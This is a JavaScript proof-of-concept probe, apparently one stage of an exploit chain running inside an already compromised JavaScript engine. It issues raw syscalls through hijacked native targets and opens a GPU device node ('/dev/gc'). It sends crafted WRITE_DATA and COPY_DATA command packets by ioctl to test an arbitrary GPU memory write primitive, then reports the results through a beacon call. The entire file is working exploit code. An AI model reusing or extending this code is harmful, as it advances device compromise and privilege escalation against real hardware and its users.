// probe315 — verify GPU memory write with the newly working TC/L2 read.
// R1: WRITE_DATA count=5, ctrl=0x80000800, {deadbeef,cafebabe,forced} to
//     0xf80028c000 (queue1 ring slack).
// R2: COPY_DATA src_sel=2 (TC/L2) from the same VA -> 0x226e, oracle read.
//   pt=0xdeadbeef -> GPU memory write VERIFIED (and read is coherent)
//   pt=0x0/other  -> write did not land (control or cache/write-through issue)
//   async crash   -> write faults on that VA
globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const VA_LO = 0x0028c000, VA_HI = 0x000000f8; // 0xf80028c000 queue1 slack
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let wfr = -2, closer = -2, rfr = -2, rd = -2, pt = 0, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function write_frame() {
  zero(F);
  write32(F + 0x30, 0xc0021000); // 4-dword NOP absorbs forced dw3
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0053700); // WRITE_DATA count=5
  write32(F + 0x08, 0x80000800);
  write32(F + 0x0c, VA_LO);
  write32(F + 0x10, VA_HI);
  write32(F + 0x14, 0xdeadbeef);
  write32(F + 0x18, 0xcafebabe);
  write32(F + 0x1c, 0x00000000); // forced third data dword
}
function read_frame() {
  zero(F);
  write32(F + 0x30, 0x80000000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0011000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100002); // src_sel=2 TC/L2, dst_sel=0 reg, confirm
  write32(F + 0x10, VA_LO);
  write32(F + 0x14, VA_HI);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  write_frame();
  const calls = [{ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'write' },
                 { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' }];
  read_frame();
  calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy' });
  calls.push({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read' });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  return calls;
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  wfr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
  closer = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2]));
  rfr = v[3] === null ? -2 : Number(BigInt.asIntN(64, v[3]));
  rd = v[4] === null ? -2 : Number(BigInt.asIntN(64, v[4]));
  pt = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P315', `fd=${fd}|write=${wfr}|close=${closer}|copy=${rfr}|read=${rd}|pt=${h(pt)}|e${e}`);
}
